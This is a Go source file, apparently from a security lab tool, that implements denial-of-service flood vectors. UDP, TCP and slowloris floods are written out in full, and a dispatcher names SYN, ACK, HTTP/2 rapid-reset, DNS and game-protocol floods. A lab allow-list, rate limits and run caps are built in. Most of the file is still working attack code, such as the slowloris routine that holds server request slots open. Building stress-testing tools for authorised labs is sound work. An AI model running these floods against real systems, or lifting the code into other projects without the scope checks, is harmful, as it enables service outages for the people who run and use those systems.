package stress

import (
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"net"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"atomic-lab/internal/propagation"
)

// VectorConfig selects one DDoS/load vector. Every vector requires an explicit
// propagation.Scope (allowed CIDRs) and refuses targets outside it.
type VectorConfig struct {
	// Vector is one of: http, http2, h2-rapid-reset, h2-continuation,
	// h2-settings, h2-ping, h2-empty-data, udp, tcp, syn, ack, slowloris, slowpost,
	// slowread, dnsq, tls-handshake, teamspeak, raknet, raknet-handshake,
	// openvpn, vse.
	// raknet-handshake is experimental: it sends a minimal fixed-size
	// RakNet OpenConnectionRequest1 packet (no request2, no MTU padding).
	Vector string
	// Targets are host:port literals (IP addresses only) for every non-URL
	// vector.
	Targets []string
	// URLs are http(s) URLs for http, http:// URLs for slowread, and
	// http/https URLs for http2/h2-* (matching h2_mode).
	URLs []string
	// Scope is the mandatory lab allow-list.
	Scope *propagation.Scope
	// Concurrency is the worker/connection count (1..256).
	Concurrency int
	// Duration caps the run (default 10s, max 5m).
	Duration time.Duration
	// MaxRequests caps total attempts (packets/connections/requests).
	MaxRequests int64
	// Timeout is the per-operation dial/write timeout.
	Timeout time.Duration
	// PayloadSize is the UDP/TCP payload size, the HTTP body size, the slowpost
	// dribble chunk size (default 1 byte, max 256), the tcp stream chunk size
	// (0 defaults to 512, max 65536), or the DNS random-label wire budget (0
	// defaults to 24). Protocol-shaped vectors (teamspeak, raknet,
	// raknet-handshake, openvpn, vse) keep a fixed wire format and accept it
	// only as an optional datagram budget (0 = fixed packet size; values below
	// the packet size or above 1472 are rejected).
	PayloadSize int
	// Method is the HTTP verb for the http vector.
	Method string
	// Randomize varies HTTP headers per request.
	Randomize bool
	// RateLimit caps total wire events per second across all workers.
	// 0 selects the safe default (100/s); explicit values are 1..1000000.
	RateLimit int
	// KeepAlive (http vector) requests keep-alive explicitly and drains
	// response bodies so the transport reuses connections. Default off.
	KeepAlive bool
	// NoCache (http vector) sends "Cache-Control: no-cache" and
	// "Pragma: no-cache" on every request. Default off.
	NoCache bool
	// ValidateResponse (protocol UDP vectors) sends one read-only probe to
	// the first target before flooding and requires a matching protocol reply.
	// Supported for vse, raknet, raknet-handshake and openvpn; teamspeak has no
	// confidently documented reply marker and skips validation. Default off.
	ValidateResponse bool
	// ResponseTimeout bounds the validation probe (defaults to Timeout when
	// zero). Only used when ValidateResponse is true.
	ResponseTimeout time.Duration
	// CacheBust enables a per-request URL cache-buster for the http vector:
	// "" (off), "query" or "path". CacheBustParam is the query key (default
	// "_cb") and is only valid for query mode. CacheBustBytes is the
	// random-byte count (default 8, range 4..32).
	CacheBust      string
	CacheBustParam string
	CacheBustBytes int
	// DNSSuffix is an optional fixed zone suffix for dnsq/dns/nxdomain. When
	// empty and no other DNS extension is set, dnsq keeps its legacy random
	// QNAME behavior. DNSRandomLabels fixes the number of random subdomain
	// labels (0 keeps the legacy random 1..3 selection).
	DNSSuffix       string
	DNSRandomLabels int
	// EDNS0 appends an empty OPT pseudo-RR to DNS queries. EDNSUDPSize is the
	// advertised UDP payload size (0 defaults to 1232; range 512..1232).
	EDNS0       bool
	EDNSUDPSize int
	// SlowReadBytes and SlowReadInterval control the slowread vector: after
	// reading response headers, 0 bytes means no body reads; otherwise up to
	// SlowReadBytes are read each SlowReadInterval (default 1s).
	// SlowReadRecvBuf optionally requests SO_RCVBUF (0 leaves it unchanged).
	SlowReadBytes    int
	SlowReadInterval time.Duration
	SlowReadRecvBuf  int
	// SlowPostInterval is the body dribble gap for slowpost and
	// slowpost-chunked (0 defaults to 2s; range 100ms..1m).
	SlowPostInterval time.Duration
	// TCPStream switches the tcp vector from one-shot burst mode to a
	// persistent data/stomp stream. TCPInterval is the gap between chunk
	// writes (0 defaults to 200ms). PayloadSize is the chunk size in stream
	// mode (0 defaults to 512, max 65536).
	TCPStream   bool
	TCPInterval time.Duration
	// TLSHandshakeMode selects the tls-handshake behavior: ""/"full" completes
	// a TLS handshake and closes; "clienthello" aborts and closes right after
	// the first successful handshake write (ClientHello). TLSCAFile optionally
	// supplies a PEM CA trust pool; when empty the system roots are used.
	// Certificate verification is never disabled. TLSServerName overrides
	// SNI/verification name without changing the dialed IP. TLSALPN is an
	// optional ALPN protocol list (HTTP/2 only accepts empty or ["h2"]).
	TLSHandshakeMode string
	TLSCAFile        string
	TLSServerName    string
	TLSALPN          []string
	// H2Mode selects the HTTP/2 transport for http2 and h2-* vectors:
	// "" (infer from URL scheme), "tls-alpn" (https) or "h2c-prior" (http).
	// H2ContinuationFrames/H2FrameBytes are only valid for h2-continuation
	// (defaults 16 frames / 1024 bytes per CONTINUATION payload).
	H2Mode               string
	H2ContinuationFrames int
	H2FrameBytes         int
}

// VectorStats is the outcome of RunVector.
type VectorStats struct {
	Vector            string           `json:"vector"`
	Attempts          int64            `json:"attempts"`
	Sent              int64            `json:"sent"`
	Bytes             int64            `json:"bytes"`
	Errors            int64            `json:"errors"`
	DurationMs        int64            `json:"duration_ms"`
	Responses         int64            `json:"responses,omitempty"`
	StatusClasses     map[string]int64 `json:"status_classes,omitempty"`
	ConnectionsOpened int64            `json:"connections_opened,omitempty"`
	PeakActive        int64            `json:"peak_active,omitempty"`
	Timeouts          int64            `json:"timeouts,omitempty"`
	HandshakesOK      int64            `json:"handshakes_ok,omitempty"`
	HandshakesFailed  int64            `json:"handshakes_failed,omitempty"`
	FramesSent        map[string]int64 `json:"frames_sent,omitempty"`
	FramesRecv        map[string]int64 `json:"frames_recv,omitempty"`
	StreamsOpened     int64            `json:"streams_opened,omitempty"`
	StreamsReset      int64            `json:"streams_reset,omitempty"`
	ChunksSent        int64            `json:"chunks_sent,omitempty"`
	BytesRead         int64            `json:"bytes_read,omitempty"`
}

// ErrUnsupportedVector is returned for an unknown vector name.
var ErrUnsupportedVector = errors.New("stress: unsupported vector")

type rateLimiter struct {
	mu       sync.Mutex
	next     time.Time
	interval time.Duration
}

const (
	// defaultRateLimit is the safe default when RateLimit is zero. Callers
	// must opt in to a higher explicit rate, up to maxRateLimit.
	defaultRateLimit = 100
	maxRateLimit     = 1_000_000
)

func normalizeRateLimit(rate int) (int, error) {
	switch {
	case rate == 0:
		return defaultRateLimit, nil
	case rate < 0 || rate > maxRateLimit:
		return 0, fmt.Errorf("stress: rate_limit %d outside 1..%d (0 selects default %d)", rate, maxRateLimit, defaultRateLimit)
	default:
		return rate, nil
	}
}

func newRateLimiter(rate int) *rateLimiter {
	if rate <= 0 {
		rate = defaultRateLimit
	}
	if rate > maxRateLimit {
		rate = maxRateLimit
	}
	return &rateLimiter{interval: time.Second / time.Duration(rate)}
}

func (l *rateLimiter) wait(ctx context.Context) bool {
	if l == nil {
		return ctx.Err() == nil
	}
	l.mu.Lock()
	now := time.Now()
	if l.next.Before(now) {
		l.next = now
	}
	t := l.next
	l.next = t.Add(l.interval)
	l.mu.Unlock()
	d := time.Until(t)
	if d <= 0 {
		return ctx.Err() == nil
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}

func reserve(counter *atomic.Int64, max int64) bool {
	for {
		cur := counter.Load()
		if cur >= max {
			return false
		}
		if counter.CompareAndSwap(cur, cur+1) {
			return true
		}
	}
}

func randomPayload(n int) []byte {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		for i := range buf {
			buf[i] = byte(i*31 + 7)
		}
	}
	return buf
}

// ParseScopedTarget validates "ip:port" against scope and returns the literal.
func ParseScopedTarget(raw string, scope *propagation.Scope, proto string) (string, int, error) {
	if scope == nil {
		return "", 0, ErrScopeRequired
	}
	h, p, err := net.SplitHostPort(strings.TrimSpace(raw))
	if err != nil {
		return "", 0, fmt.Errorf("stress: invalid target %q: %w", raw, err)
	}
	ip := net.ParseIP(h)
	if ip == nil {
		return "", 0, fmt.Errorf("%w: target %q is not an IP literal", ErrOutOfScope, raw)
	}
	port, err := strconv.Atoi(p)
	if err != nil || port < 1 || port > 65535 {
		return "", 0, fmt.Errorf("stress: invalid port in %q", raw)
	}
	if err := scope.Check(propagation.Target{Address: ip.String(), Port: port, Protocol: proto}); err != nil {
		return "", 0, fmt.Errorf("%w: %s", ErrOutOfScope, raw)
	}
	return net.JoinHostPort(ip.String(), strconv.Itoa(port)), port, nil
}

// RunVector dispatches to the requested flood vector.
func RunVector(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	if cfg.Scope == nil {
		return VectorStats{}, ErrScopeRequired
	}
	rate, err := normalizeRateLimit(cfg.RateLimit)
	if err != nil {
		return VectorStats{}, err
	}
	cfg.RateLimit = rate
	vector := strings.ToLower(strings.TrimSpace(cfg.Vector))
	if vector == "" {
		vector = "http"
	}
	conc := cfg.Concurrency
	if conc <= 0 {
		conc = 16
	}
	if conc > 256 {
		return VectorStats{}, errors.New("stress: concurrency exceeds lab cap 256")
	}
	duration := cfg.Duration
	if duration <= 0 {
		duration = 10 * time.Second
	}
	if duration > 5*time.Minute {
		return VectorStats{}, errors.New("stress: duration exceeds lab cap 5m")
	}
	maxReq := cfg.MaxRequests
	if maxReq <= 0 {
		maxReq = 100_000
	}
	if maxReq > 10_000_000 {
		return VectorStats{}, errors.New("stress: max_requests exceeds lab cap 10000000")
	}
	timeout := cfg.Timeout
	if timeout <= 0 {
		timeout = 3 * time.Second
	}
	if cfg.ResponseTimeout <= 0 {
		cfg.ResponseTimeout = timeout
	}
	cfg.Concurrency, cfg.Duration, cfg.MaxRequests, cfg.Timeout = conc, duration, maxReq, timeout

	if vector == "http" {
		urls := cfg.URLs
		if len(urls) == 0 {
			urls = cfg.Targets
		}
		st, err := Run(ctx, Config{
			URLs: urls, Scope: cfg.Scope, Concurrency: conc, Duration: duration,
			MaxRequests: int(maxReq), Timeout: timeout, RateLimit: cfg.RateLimit,
			Method: cfg.Method, BodySize: cfg.PayloadSize, RandomizeHeaders: cfg.Randomize,
			KeepAlive: cfg.KeepAlive, NoCache: cfg.NoCache,
			CacheBust: cfg.CacheBust, CacheBustParam: cfg.CacheBustParam, CacheBustBytes: cfg.CacheBustBytes,
		})
		if err != nil {
			return VectorStats{}, err
		}
		return VectorStats{
			Vector: "http", Attempts: st.Requests, Sent: st.Sent, Responses: st.Responses,
			StatusClasses: st.StatusClasses, Errors: st.Errors, DurationMs: st.DurationMs,
		}, nil
	}

	if vector == "slowread" {
		return runSlowRead(ctx, cfg)
	}
	if vector == "http2" {
		return runHTTP2(ctx, cfg)
	}
	if isH2FrameVector(vector) {
		return runH2Frames(ctx, cfg, vector)
	}

	if len(cfg.Targets) == 0 {
		return VectorStats{}, errors.New("stress: no targets")
	}
	normalized := make([]string, 0, len(cfg.Targets))
	for _, raw := range cfg.Targets {
		t, _, err := ParseScopedTarget(raw, cfg.Scope, vector)
		if err != nil {
			return VectorStats{}, err
		}
		normalized = append(normalized, t)
	}
	cfg.Targets = normalized

	switch vector {
	case "udp":
		return runUDP(ctx, cfg)
	case "tcp":
		return runTCP(ctx, cfg)
	case "slowloris":
		return runSlowloris(ctx, cfg)
	case "slowpost":
		interval, err := slowBodyInterval(cfg.SlowPostInterval)
		if err != nil {
			return VectorStats{}, err
		}
		return runSlowPost(ctx, cfg, interval)
	case "slowpost-chunked":
		interval, err := slowBodyInterval(cfg.SlowPostInterval)
		if err != nil {
			return VectorStats{}, err
		}
		return runSlowPostChunked(ctx, cfg, interval)
	case "tls-handshake":
		return runTLSHandshake(ctx, cfg)
	case "syn":
		return runSYN(ctx, cfg)
	case "ack":
		return runACK(ctx, cfg)
	case "dnsq", "dns", "nxdomain":
		return runDNSQ(ctx, cfg)
	case "teamspeak":
		return runProtocolUDP(ctx, cfg, "teamspeak", teamspeakStatusQueryLen, buildTeamSpeakStatusQuery)
	case "raknet":
		return runProtocolUDP(ctx, cfg, "raknet", raknetUnconnectedPingLen, buildRakNetUnconnectedPing)
	case "raknet-handshake":
		return runProtocolUDP(ctx, cfg, "raknet-handshake", raknetOpenConnectionRequest1Len, buildRakNetOpenConnectionRequest1)
	case "openvpn":
		return runProtocolUDP(ctx, cfg, "openvpn", openvpnHardResetLen, buildOpenVPNHardReset)
	case "vse":
		return runProtocolUDP(ctx, cfg, "vse", vseA2SInfoQueryLen, buildVSEA2SInfoQuery)
	default:
		return VectorStats{}, fmt.Errorf("%w: %s", ErrUnsupportedVector, vector)
	}
}

func runUDP(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	size := cfg.PayloadSize
	if size <= 0 {
		size = 512
	}
	if size > 65507 {
		return VectorStats{}, errors.New("stress: udp payload exceeds 65507 bytes")
	}
	targets := make([]*net.UDPAddr, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveUDPAddr("udp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a)
	}
	payload := randomPayload(size)
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var conn *net.UDPConn
			var cur string
			defer func() {
				if conn != nil {
					_ = conn.Close()
				}
			}()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				tgt := targets[int(next.Add(1)-1)%len(targets)]
				if conn == nil || cur != tgt.String() {
					if conn != nil {
						_ = conn.Close()
						conn = nil
					}
					c, err := net.DialUDP("udp", nil, tgt)
					if err != nil {
						errCount.Add(1)
						continue
					}
					conn, cur = c, tgt.String()
				}
				_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
				n, err := conn.Write(payload)
				if err != nil {
					errCount.Add(1)
					_ = conn.Close()
					conn = nil
					continue
				}
				sent.Add(1)
				bytesSent.Add(int64(n))
			}
		}()
	}
	wg.Wait()
	return VectorStats{Vector: "udp", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(), Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds()}, nil
}

func runTCP(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	if cfg.TCPStream {
		return runTCPStream(ctx, cfg)
	}
	if cfg.TCPInterval != 0 {
		return VectorStats{}, errors.New("stress: tcp_interval requires tcp_stream=true")
	}
	size := cfg.PayloadSize
	if size < 0 || size > 1<<20 {
		return VectorStats{}, errors.New("stress: tcp payload size outside 0..1048576")
	}
	targets := make([]string, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveTCPAddr("tcp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a.String())
	}
	payload := randomPayload(size)
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var connectionsOpened atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	dialer := net.Dialer{Timeout: cfg.Timeout}
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				tgt := targets[int(next.Add(1)-1)%len(targets)]
				conn, err := dialer.DialContext(runCtx, "tcp", tgt)
				if err != nil {
					errCount.Add(1)
					continue
				}
				connectionsOpened.Add(1)
				if len(payload) == 0 {
					sent.Add(1)
				} else {
					_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
					n, err := conn.Write(payload)
					if n > 0 {
						bytesSent.Add(int64(n))
					}
					if err != nil || n != len(payload) {
						errCount.Add(1)
					} else {
						sent.Add(1)
					}
				}
				_ = conn.Close()
			}
		}()
	}
	wg.Wait()
	return VectorStats{
		Vector: "tcp", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(),
		Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds(),
		ConnectionsOpened: connectionsOpened.Load(),
	}, nil
}

func runSlowloris(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	targets := make([]string, 0, len(cfg.Targets))
	hosts := make([]string, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveTCPAddr("tcp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a.String())
		hosts = append(hosts, a.IP.String())
	}
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	dialer := net.Dialer{Timeout: cfg.Timeout}
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func(w int) {
			defer wg.Done()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				idx := int(next.Add(1)-1) % len(targets)
				conn, err := dialer.DialContext(runCtx, "tcp", targets[idx])
				if err != nil {
					errCount.Add(1)
					continue
				}
				// Announce a request but never finish the header block: the
				// server keeps the connection (and a request slot) open.
				head := fmt.Sprintf("GET /%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\nX-Request-Id: %d\r\n", attempts.Load(), hosts[idx], next.Load())
				_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
				if n, err := conn.Write([]byte(head)); err != nil {
					errCount.Add(1)
					_ = conn.Close()
					continue
				} else {
					bytesSent.Add(int64(n))
					sent.Add(1)
				}
				ticker := time.NewTicker(3 * time.Second)
				keep := true
				for keep {
					select {
					case <-runCtx.Done():
						keep = false
					case <-ticker.C:
						if !limiter.wait(runCtx) {
							keep = false
							continue
						}
						_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
						if n, err := conn.Write([]byte(fmt.Sprintf("X-Pad-%d: keep-alive\r\n", next.Add(1)))); err != nil {
							errCount.Add(1)
							keep = false
						} else {
							bytesSent.Add(int64(n))
						}
					}
				}
				ticker.Stop()
				_ = conn.Close()
			}
		}(w)
	}
	wg.Wait()
	return VectorStats{Vector: "slowloris", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(), Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds()}, nil
}
